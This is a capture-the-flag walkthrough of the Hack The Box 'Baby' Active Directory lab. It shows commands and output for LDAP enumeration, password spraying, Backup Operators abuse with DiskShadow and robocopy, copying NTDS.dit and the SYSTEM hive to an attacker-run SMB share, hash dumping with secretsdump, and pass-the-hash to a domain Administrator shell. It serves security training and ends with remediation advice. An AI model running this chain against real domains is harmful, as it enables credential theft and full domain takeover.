---
title: "Baby 👶"
date: 2026-12-09
summary: "An easy-difficulty Active Directory lab where an anonymous LDAP bind reads an initial password from a user's description, a spray finds another account that still has it and must change it, and Backup Operators membership lets us copy NTDS.dit out of a DiskShadow snapshot of the domain controller."
platforms: ["Hack The Box"]
tags: ["Active Directory"]
difficulty: "Easy"
cover:
  image: "images/machine-card.png"
  alt: "Baby machine card"
  hidden: true
---

In this walkthrough, we will be compromising Baby, an easy-difficulty Active Directory machine from Hack The Box. The engagement starts with VPN access to a single domain controller and no credentials. The domain controller answers anonymous LDAP searches, and `Teresa.Bell`'s description holds an initial password. It fails for that account, but a spray across every user shows `Caroline.Robinson` still has it and must change it at next logon, so we set a password of our own and get a WinRM shell. `Caroline.Robinson` is in Backup Operators, and the registry hives NetExec's `backup_operator` module saves yield only the domain controller's local DSRM Administrator, whose hash fails against the domain. A DiskShadow snapshot and a backup-mode copy get us NTDS.dit instead, `reg save` gets the SYSTEM hive, and the domain Administrator's NT hash from the two opens a shell on the domain controller.

![Baby machine card](images/machine-card.png)

Created by: [xct](https://app.hackthebox.com/machines/Baby)

Let's get started.

## Scope

**Target:** `10.129.96.242`

## RustScan

We start with RustScan to find the open ports quickly. It hands them straight to Nmap, which identifies service versions with `-sV` and runs the default script set with `-sC` to pull banners, certificates, and other details.

```
rustscan -a 10.129.96.242 -- -sC -sV
```

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 127 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 127 Microsoft Windows Kerberos (server time: 2026-12-09 22:23:17Z)
135/tcp   open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 127 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds? syn-ack ttl 127
464/tcp   open  kpasswd5?     syn-ack ttl 127
593/tcp   open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped    syn-ack ttl 127
3268/tcp  open  ldap          syn-ack ttl 127 Microsoft Windows Active Directory LDAP (Domain: baby.vl, Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped    syn-ack ttl 127
3389/tcp  open  ms-wbt-server syn-ack ttl 127 Microsoft Terminal Services
| ssl-cert: Subject: commonName=BabyDC.baby.vl
| Issuer: commonName=BabyDC.baby.vl
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-08T22:18:26
| Not valid after:  2027-06-09T22:18:26
| MD5:     a0e6 61c7 4a7a 3ee0 1610 8673 b94d 2ff0
| SHA-1:   4cd4 3c82 429f 7cf0 2ba4 def8 9ffc 9f21 bfcc 5b5b
| SHA-256: b95c 6e33 fdbb 654d 586c b16f d74a 5337 e629 e845 8c33 bdab 98f4 bacf 501e 5e1f
|_ssl-date: 2026-12-09T22:24:26+00:00; -34s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: BABY
|   NetBIOS_Domain_Name: BABY
|   NetBIOS_Computer_Name: BABYDC
|   DNS_Domain_Name: baby.vl
|   DNS_Computer_Name: BabyDC.baby.vl
|   DNS_Tree_Name: baby.vl
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-09T22:24:06+00:00
5985/tcp  open  http          syn-ack ttl 127 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 127 .NET Message Framing
49616/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49628/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49664/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
55533/tcp open  ncacn_http    syn-ack ttl 127 Microsoft Windows RPC over HTTP 1.0
55534/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
57783/tcp open  msrpc         syn-ack ttl 127 Microsoft Windows RPC
Service Info: Host: BABYDC; OS: Windows; CPE: cpe:/o:microsoft:windows
```

Standard domain controller ports across the board. DNS on 53, Kerberos on 88, LDAP on 389, LDAPS on 636, the global catalog on 3268 and 3269, SMB on 445, RDP on 3389, and WinRM on 5985. The LDAP banner gives us the domain as `baby.vl` and the RDP certificate names the host `BabyDC.baby.vl`, so we add both to `/etc/hosts` before continuing.

## SMB Enumeration

With no credentials the cheapest thing to test is anonymous access, so we check a null session and enumerate shares.

```
nxc smb 10.129.96.242 -u '' -p '' --shares
```

```
SMB         10.129.96.242   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.96.242   445    BABYDC           [+] baby.vl\: 
SMB         10.129.96.242   445    BABYDC           [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

The null logon is accepted, but the share listing comes back `STATUS_ACCESS_DENIED`. We try Guest next.

```
nxc smb 10.129.96.242 -u 'Guest' -p '' --shares
```

```
SMB         10.129.96.242   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Guest: STATUS_ACCOUNT_DISABLED 
```

`STATUS_ACCOUNT_DISABLED` puts Guest out of play. An arbitrary username is the last check.

```
nxc smb 10.129.96.242 -u 'anonymous' -p '' --shares
```

```
SMB         10.129.96.242   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\anonymous: STATUS_LOGON_FAILURE
```

![Unauthenticated SMB attempts](images/smb-anonymous-refused.png)

*NetExec's null session, Guest, and arbitrary username attempts, none of them able to list shares*

Refused.

## Access as Caroline.Robinson

LDAP on 389 is next. ldapsearch queries an LDAP directory, and `-x` with no bind DN sends an anonymous simple bind, so we ask every object under `DC=baby,DC=vl` for its `sAMAccountName` and `description`. The output is trimmed to the `dev` and `it` groups and their users.

```
ldapsearch -x -LLL -H ldap://10.129.96.242 -b "DC=baby,DC=vl" "(objectClass=*)" sAMAccountName description
```

```
dn: CN=dev,CN=Users,DC=baby,DC=vl
sAMAccountName: dev

dn: CN=Jacqueline Barnett,OU=dev,DC=baby,DC=vl
sAMAccountName: Jacqueline.Barnett

dn: CN=Ashley Webb,OU=dev,DC=baby,DC=vl
sAMAccountName: Ashley.Webb

dn: CN=Hugh George,OU=dev,DC=baby,DC=vl
sAMAccountName: Hugh.George

dn: CN=Leonard Dyer,OU=dev,DC=baby,DC=vl
sAMAccountName: Leonard.Dyer

dn: CN=Ian Walker,OU=dev,DC=baby,DC=vl

dn: CN=it,CN=Users,DC=baby,DC=vl
sAMAccountName: it

dn: CN=Connor Wilkinson,OU=it,DC=baby,DC=vl
sAMAccountName: Connor.Wilkinson

dn: CN=Joseph Hughes,OU=it,DC=baby,DC=vl
sAMAccountName: Joseph.Hughes

dn: CN=Kerry Wilson,OU=it,DC=baby,DC=vl
sAMAccountName: Kerry.Wilson

dn: CN=Teresa Bell,OU=it,DC=baby,DC=vl
description: Set initial password to BabyStart123!
sAMAccountName: Teresa.Bell

dn: CN=Caroline Robinson,OU=it,DC=baby,DC=vl
```

![Anonymous LDAP search](images/ldapsearch-anonymous.png)

*ldapsearch over an anonymous bind, with Teresa.Bell's description holding an initial password*

A domain controller refuses anonymous searches of the directory by default, and this one answers them. `Teresa.Bell`'s description reads `Set initial password to BabyStart123!`, and two entries, `Ian Walker` and `Caroline Robinson`, come back with no `sAMAccountName`.

We test the password against `Teresa.Bell`.

```
nxc smb 10.129.96.242 -u 'teresa.bell' -p 'BabyStart123!' --shares
```

```
SMB         10.129.96.242   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\teresa.bell:BabyStart123! STATUS_LOGON_FAILURE
```

![Teresa.Bell login refused](images/teresa-bell-refused.png)

*NetExec testing BabyStart123! against Teresa.Bell, refused with STATUS_LOGON_FAILURE*

No luck. An administrator who sets one initial password may have set it on other new accounts too, so we spray it across every user. We save the usernames to `users.txt`, writing `Ian.Walker` and `Caroline.Robinson` in the `First.Last` form the rest use.

```
nxc smb 10.129.96.242 -u 'users.txt' -p 'BabyStart123!'
```

```
SMB         10.129.96.242   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Jacqueline.Barnett:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Ashley.Webb:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Hugh.George:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Leonard.Dyer:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Ian.Walker:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Connor.Wilkinson:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Joseph.Hughes:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Kerry.Wilson:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Teresa.Bell:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Caroline.Robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE 
```

![Password spray](images/password-spray.png)

*NetExec spraying BabyStart123! across the domain users, with STATUS_PASSWORD_MUST_CHANGE for Caroline.Robinson*

Every account fails except `Caroline.Robinson`, which returns `STATUS_PASSWORD_MUST_CHANGE`. NTLM checks the password before account restrictions, so that status confirms `BabyStart123!` is correct, and the account has to set a new password at next logon.

NetExec's `change-password` module covers that case. It binds to SAMR (Security Account Manager Remote) anonymously and submits the old password with the new one, and the old password is what authorizes the change.

```
nxc smb 10.129.96.242 -u 'Caroline.Robinson' -p 'BabyStart123!' -M change-password -o NEWPASS=0xB1rdWasHere1337!
```

```
SMB         10.129.96.242   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Caroline.Robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE 
CHANGE-P... 10.129.96.242   445    BABYDC           [+] Successfully changed password for Caroline.Robinson
```

![Password change](images/change-password.png)

*NetExec's change-password module setting a new password for Caroline.Robinson*

Changed. We validate the new password with NetExec.

```
nxc smb 10.129.96.242 -u 'caroline.robinson' -p '0xB1rdWasHere1337!' --shares
```

```
SMB         10.129.96.242   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.96.242   445    BABYDC           [+] baby.vl\caroline.robinson:0xB1rdWasHere1337! 
SMB         10.129.96.242   445    BABYDC           [*] Enumerated shares
SMB         10.129.96.242   445    BABYDC           Share           Permissions     Remark
SMB         10.129.96.242   445    BABYDC           -----           -----------     ------
SMB         10.129.96.242   445    BABYDC           ADMIN$          READ            Remote Admin
SMB         10.129.96.242   445    BABYDC           C$              READ,WRITE      Default share
SMB         10.129.96.242   445    BABYDC           IPC$            READ            Remote IPC
SMB         10.129.96.242   445    BABYDC           NETLOGON        READ            Logon server share 
SMB         10.129.96.242   445    BABYDC           SYSVOL          READ            Logon server share
```

![Caroline.Robinson SMB access](images/caroline-shares.png)

*Validating Caroline.Robinson credentials with NetExec*

The new password works. NetExec reports READ on `ADMIN$` and READ,WRITE on `C$`, but no `(Pwn3d!)`.

## BloodHound Enumeration

With a working credential, we collect BloodHound data. We point NetExec at the DC for DNS with `--dns-server` so the collector can resolve the domain records it asks for.

```
nxc ldap 10.129.96.242 -u 'caroline.robinson' -p '0xB1rdWasHere1337!' --bloodhound --collection All --dns-server 10.129.96.242
```

```
LDAP        10.129.96.242   389    BABYDC           [*] Windows Server 2022 Build 20348 (name:BABYDC) (domain:baby.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.96.242   389    BABYDC           [+] baby.vl\caroline.robinson:0xB1rdWasHere1337! (Pwn3d!)
LDAP        10.129.96.242   389    BABYDC           Resolved collection methods: localadmin, objectprops, acl, session, group, trusts, container, rdp, psremote, dcom
LDAP        10.129.96.242   389    BABYDC           Done in 0M 20S
LDAP        10.129.96.242   389    BABYDC           Compressing output into /home/kali/.nxc/logs/BABYDC_10.129.96.242_2026-12-09_181104_bloodhound.zip
```

This time the login comes back `(Pwn3d!)`. Over LDAP, NetExec's `(Pwn3d!)` means the account sits, directly or through nested groups, in Domain Admins, Enterprise Admins, Administrators, Server Operators, or Backup Operators. We import the data, and BloodHound shows `Caroline.Robinson` as a direct member of Backup Operators and a member of Remote Management Users through the `it` group.

![BloodHound Caroline.Robinson groups](images/bloodhound-caroline-groups.png)

*BloodHound showing Caroline.Robinson membership in Backup Operators, and in Remote Management Users through it*

## Shell as Caroline.Robinson (user.txt)

Remote Management Users governs WinRM access, so we connect with Evil-WinRM.

```
evil-winrm -i '10.129.96.242' -u 'caroline.robinson' -p '0xB1rdWasHere1337!'
```

![Evil-WinRM shell as Caroline.Robinson](images/user-flag.png)

*The Evil-WinRM session as Caroline.Robinson with user.txt listed on the desktop*

`user.txt` is on `Caroline.Robinson`'s desktop.

## NTDS Dump

Backup Operators holds SeBackupPrivilege, which lets a member read any file on the host regardless of its DACL. NetExec's `backup_operator` module uses that to back up the `SAM`, `SYSTEM`, and `SECURITY` registry hives from the domain controller and parse them locally. The account it recovers from the SAM is the domain controller's own local Administrator, the DSRM account, which lives in the DC's local database rather than in Active Directory. We run it from Kali as `Caroline.Robinson`.

```
nxc smb 10.129.96.242 -u 'caroline.robinson' -p '0xB1rdWasHere1337!' -M backup_operator
```

```
SMB         10.129.96.242   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.96.242   445    BABYDC           [+] baby.vl\caroline.robinson:0xB1rdWasHere1337! 
BACKUP_O... 10.129.96.242   445    BABYDC           [*] Triggering RemoteRegistry to start through named pipe...
BACKUP_O... 10.129.96.242   445    BABYDC           Saved HKLM\SAM to \\10.129.96.242\SYSVOL\SAM
BACKUP_O... 10.129.96.242   445    BABYDC           Saved HKLM\SYSTEM to \\10.129.96.242\SYSVOL\SYSTEM
BACKUP_O... 10.129.96.242   445    BABYDC           Saved HKLM\SECURITY to \\10.129.96.242\SYSVOL\SECURITY
SMB         10.129.96.242   445    BABYDC           [*] Copying "SAM" to "/home/kali/.nxc/logs/BABYDC_10.129.96.242_2026-12-09_210032.SAM"
SMB         10.129.96.242   445    BABYDC           [+] File "SAM" was downloaded to "/home/kali/.nxc/logs/BABYDC_10.129.96.242_2026-12-09_210032.SAM"
SMB         10.129.96.242   445    BABYDC           [*] Copying "SECURITY" to "/home/kali/.nxc/logs/BABYDC_10.129.96.242_2026-12-09_210032.SECURITY"
SMB         10.129.96.242   445    BABYDC           [+] File "SECURITY" was downloaded to "/home/kali/.nxc/logs/BABYDC_10.129.96.242_2026-12-09_210032.SECURITY"
SMB         10.129.96.242   445    BABYDC           [*] Copying "SYSTEM" to "/home/kali/.nxc/logs/BABYDC_10.129.96.242_2026-12-09_210032.SYSTEM"
SMB         10.129.96.242   445    BABYDC           [+] File "SYSTEM" was downloaded to "/home/kali/.nxc/logs/BABYDC_10.129.96.242_2026-12-09_210032.SYSTEM"
BACKUP_O... 10.129.96.242   445    BABYDC           Administrator:500:aad3b435b51404eeaad3b435b51404ee:8d992faed38128ae85e95fa35868bb43:::
BACKUP_O... 10.129.96.242   445    BABYDC           Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BACKUP_O... 10.129.96.242   445    BABYDC           DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BACKUP_O... 10.129.96.242   445    BABYDC           BABY\BABYDC$:aes256-cts-hmac-sha1-96:1a7d22edfaf3a8083f96a0270da971b4a42822181db117cf98c68c8f76bcf192
BACKUP_O... 10.129.96.242   445    BABYDC           BABY\BABYDC$:aes128-cts-hmac-sha1-96:406b057cd3a92a9cc719f23b0821a45b
BACKUP_O... 10.129.96.242   445    BABYDC           BABY\BABYDC$:des-cbc-md5:4c38987cba570e0b
BACKUP_O... 10.129.96.242   445    BABYDC           BABY\BABYDC$:plain_password_hex:0d43eb797b84b0b440fbcb0d89fea14f8458970482b891850f2d2106c7c08447f2aa725adc71c58241311e5cebf5b75d43f5b541a43d583665ea4669bee9d1910c4ee1f4703104fccf44eb3ac2b3bb31ed1712e4fca7e416d3bd561993cd88a9750b0a04466909e51660a3fec061e9f5a51e8e10fe8c2653cd610140611ea9cd2fc1f436829369373bfb51fc5214666a9073e7a8124f4a07414ee0a7e565f24745f2ec5f134e7b7dca577813e5e82867ea33b16a1797c51703731eb1e4273db597063d62cb7f1c1a0faae15ab06aadea286b87cf6f2d28127fb948113c6b57c92a97c1aad038f958404b27f6e6d6fba5
BACKUP_O... 10.129.96.242   445    BABYDC           BABY\BABYDC$:aad3b435b51404eeaad3b435b51404ee:3d538eabff6633b62dbaa5fb5ade3b4d:::
BACKUP_O... 10.129.96.242   445    BABYDC           dpapi_machinekey:0xe620195f1a5e2d71842bbad9877d7c3ca8a31eda
dpapi_userkey:0x026920834cd39c2e8ba9401c44a8869fe6be0555
BACKUP_O... 10.129.96.242   445    BABYDC           NL$KM:b696c77e178a0cdd8c39c20aa2912444a2e44dc2095946c07f95ea11cb7fcb72ec2e5a06011b26fe6da7880fa5e71fa596cde53fa0065ec1a501a1ce8c247695
SMB         10.129.96.242   445    BABYDC           [-] baby.vl\Administrator:8d992faed38128ae85e95fa35868bb43 STATUS_LOGON_FAILURE 
BACKUP_O... 10.129.96.242   445    BABYDC           [*] Use the domain admin account to clean the file on the remote host
BACKUP_O... 10.129.96.242   445    BABYDC           [*] netexec smb dc_ip -u user -p pass -x "del C:\Windows\sysvol\sysvol\SECURITY && del C:\Windows\sysvol\sysvol\SAM && del C:\Windows\sysvol\sysvol\SYSTEM"
```

![NetExec backup_operator saving the hives](images/backup-operator-hives.png)

*NetExec's backup_operator module saving the registry hives, with the local Administrator hash refused as baby.vl\Administrator*

The module tries that hash as `baby.vl\Administrator` and gets `STATUS_LOGON_FAILURE`, and no NTDS dump follows. We also try it over WinRM.

```
evil-winrm -i '10.129.96.242' -u 'administrator' -H '8d992faed38128ae85e95fa35868bb43'
```

```
Evil-WinRM shell v4.1
                                        
Info: Establishing connection to remote endpoint
                                        
Error: Cannot establish connection to remote endpoint. Check credentials and network.
                                        
Error: WinRM::WinRMAuthorizationError: WinRM::WinRMAuthorizationError
```

![Evil-WinRM login refused](images/winrm-dsrm-refused.png)

*Evil-WinRM refusing the local Administrator hash from the SAM with a WinRMAuthorizationError*

Refused there too, so the DSRM account does not share the domain Administrator's password. The domain Administrator's hash is in NTDS.dit, so we go after the database itself.

NTDS.dit is locked while AD runs, so we copy it out of a shadow copy. Backup Operators can request shadow copies from VSS (Volume Shadow Copy Service), and DiskShadow, the shadow copy tool built into Windows Server, runs a script of its commands with `/s`. `shadow.txt` takes a persistent snapshot of `C:` with the VSS writers left out and exposes it as `Z:`, and only a persistent snapshot can be exposed.

```
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context persistent nowriters
add volume C: alias cdrive
create
expose %cdrive% Z:
```

DiskShadow does not run the script with Unix line endings, so on Kali we add a carriage return to the end of every line.

```
sed -i 's/$/\r/' shadow.txt
```

In the `Caroline.Robinson` Evil-WinRM session, we upload it.

```
upload shadow.txt
```

```
Info: Uploading /home/kali/Desktop/ctf/HTB/windows/easy/baby/shadow.txt to C:\Users\Caroline.Robinson\Documents\shadow.txt
                                        
Info: Upload successful!
```

Then we run it.

```
diskshadow /s shadow.txt
```

```
Microsoft DiskShadow version 1.0
Copyright (C) 2013 Microsoft Corporation
On computer:  BABYDC,  12/10/2026 12:22:20 AM

-> set verbose on
-> set metadata C:\Windows\Temp\meta.cab
-> set context persistent nowriters
-> add volume C: alias cdrive
-> create

Alias cdrive for shadow ID {f455015b-4551-4aa7-95d9-961bc184eb94} set as environment variable.
Alias VSS_SHADOW_SET for shadow set ID {db671935-de53-44be-a88b-4ecf2066f731} set as environment variable.
Inserted file Manifest.xml into .cab file meta.cab
Inserted file DisBE97.tmp into .cab file meta.cab

Querying all shadow copies with the shadow copy set ID {db671935-de53-44be-a88b-4ecf2066f731}

        * Shadow copy ID = {f455015b-4551-4aa7-95d9-961bc184eb94}               %cdrive%
                - Shadow copy set: {db671935-de53-44be-a88b-4ecf2066f731}       %VSS_SHADOW_SET%
                - Original count of shadow copies = 1
                - Original volume name: \\?\Volume{711fc68a-0000-0000-0000-100000000000}\ [C:\]
                - Creation time: 12/10/2026 12:22:21 AM
                - Shadow copy device name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1
                - Originating machine: BabyDC.baby.vl
                - Service machine: BabyDC.baby.vl
                - Not exposed
                - Provider ID: {b5946137-7b9f-4925-af80-51abd60b20d5}
                - Attributes:  No_Auto_Release Persistent No_Writers Differential

Number of shadow copies listed: 1
-> expose %cdrive% Z:
-> %cdrive% = {f455015b-4551-4aa7-95d9-961bc184eb94}
The shadow copy was successfully exposed as Z:\.
```

The snapshot is up as `Z:`. `robocopy /b` copies in backup mode, which uses SeBackupPrivilege to read a file regardless of its DACL, so we copy `ntds.dit` out of `Z:\Windows\NTDS` into `C:\Windows\Temp`.

```
robocopy /b Z:\Windows\NTDS C:\Windows\Temp ntds.dit
```

![robocopy summary](images/robocopy-ntds.png)

*robocopy's summary after the backup-mode copy, with one file and 16 MB copied*

NTDS.dit encrypts its hashes with a password encryption key (PEK), and the PEK is itself encrypted with the boot key, which lives in the SYSTEM hive. We save that hive with `reg save` as well.

```
reg save HKLM\SYSTEM C:\Windows\Temp\SYSTEM
```

```
The operation completed successfully.
```

We move both files to Kali over SMB rather than with Evil-WinRM's download, starting a share on our host with impacket-smbserver.

```
impacket-smbserver share ./ -smb2support
```

In the `Caroline.Robinson` session, we copy both files to it, and `copy` prints nothing when it works.

```
copy C:\Windows\Temp\ntds.dit \\10.10.15.34\share\ntds.dit
copy C:\Windows\Temp\SYSTEM \\10.10.15.34\share\SYSTEM
```

With both files on our host, impacket-secretsdump parses them locally. The output is trimmed after the NT hashes.

```
impacket-secretsdump -ntds ntds.dit -system SYSTEM LOCAL
```

```
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Target system bootKey: 0x191d5d3fd5b0b51888453de8541d7e88
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Searching for pekList, be patient
[*] PEK # 0 found and decrypted: 41d56bf9b458d01951f592ee4ba00ea6
[*] Reading and decrypting hashes from ntds.dit 
Administrator:500:aad3b435b51404eeaad3b435b51404ee:ee4457ae59f1e3fbd764e33d9cef123d:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
BABYDC$:1000:aad3b435b51404eeaad3b435b51404ee:3d538eabff6633b62dbaa5fb5ade3b4d:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:6da4842e8c24b99ad21a92d620893884:::
baby.vl\Jacqueline.Barnett:1104:aad3b435b51404eeaad3b435b51404ee:20b8853f7aa61297bfbc5ed2ab34aed8:::
baby.vl\Ashley.Webb:1105:aad3b435b51404eeaad3b435b51404ee:02e8841e1a2c6c0fa1f0becac4161f89:::
baby.vl\Hugh.George:1106:aad3b435b51404eeaad3b435b51404ee:f0082574cc663783afdbc8f35b6da3a1:::
baby.vl\Leonard.Dyer:1107:aad3b435b51404eeaad3b435b51404ee:b3b2f9c6640566d13bf25ac448f560d2:::
baby.vl\Ian.Walker:1108:aad3b435b51404eeaad3b435b51404ee:0e440fd30bebc2c524eaaed6b17bcd5c:::
baby.vl\Connor.Wilkinson:1110:aad3b435b51404eeaad3b435b51404ee:e125345993f6258861fb184f1a8522c9:::
baby.vl\Joseph.Hughes:1112:aad3b435b51404eeaad3b435b51404ee:31f12d52063773769e2ea5723e78f17f:::
baby.vl\Kerry.Wilson:1113:aad3b435b51404eeaad3b435b51404ee:181154d0dbea8cc061731803e601d1e4:::
baby.vl\Teresa.Bell:1114:aad3b435b51404eeaad3b435b51404ee:7735283d187b758f45c0565e22dc20d8:::
baby.vl\Caroline.Robinson:1115:aad3b435b51404eeaad3b435b51404ee:5fa67a134024d41bb4ff8bfd7da5e2b5:::
```

![impacket-secretsdump parsing NTDS.dit](images/secretsdump-ntds.png)

*impacket-secretsdump parsing ntds.dit with the boot key from SYSTEM, with the domain Administrator hash recovered*

The dump gives us the domain Administrator's NT hash, `ee4457ae59f1e3fbd764e33d9cef123d`.

## Shell as Administrator (root.txt)

We log in to BABYDC over WinRM with `Administrator`'s NT hash.

```
evil-winrm -i '10.129.96.242' -u 'administrator' -H 'ee4457ae59f1e3fbd764e33d9cef123d'
```

![Evil-WinRM as Administrator on BABYDC](images/root-flag.png)

*The Evil-WinRM session on BABYDC as Administrator with root.txt listed on the desktop*

We have a shell on the domain controller as the domain Administrator, so the domain is fully compromised. `root.txt` is on the Administrator's desktop.

## Final Thoughts

I took the hash from the backup_operator run for the domain Administrator's at first, and it was the failed Evil-WinRM login that sent me after NTDS.dit. Evil-WinRM's download gave me trouble too, so the database and the SYSTEM hive went to Kali over an SMB share.

Anonymous LDAP searches should be switched back off. Credentials belong in a password manager, not a directory description, and an initial password has to be unique to its account, since anyone who knows it can set the new one before the owner logs in. Backup Operators is tier 0 on a domain controller, since SeBackupPrivilege reads NTDS.dit and the SYSTEM hive that decrypts it.

— 0xB1rd
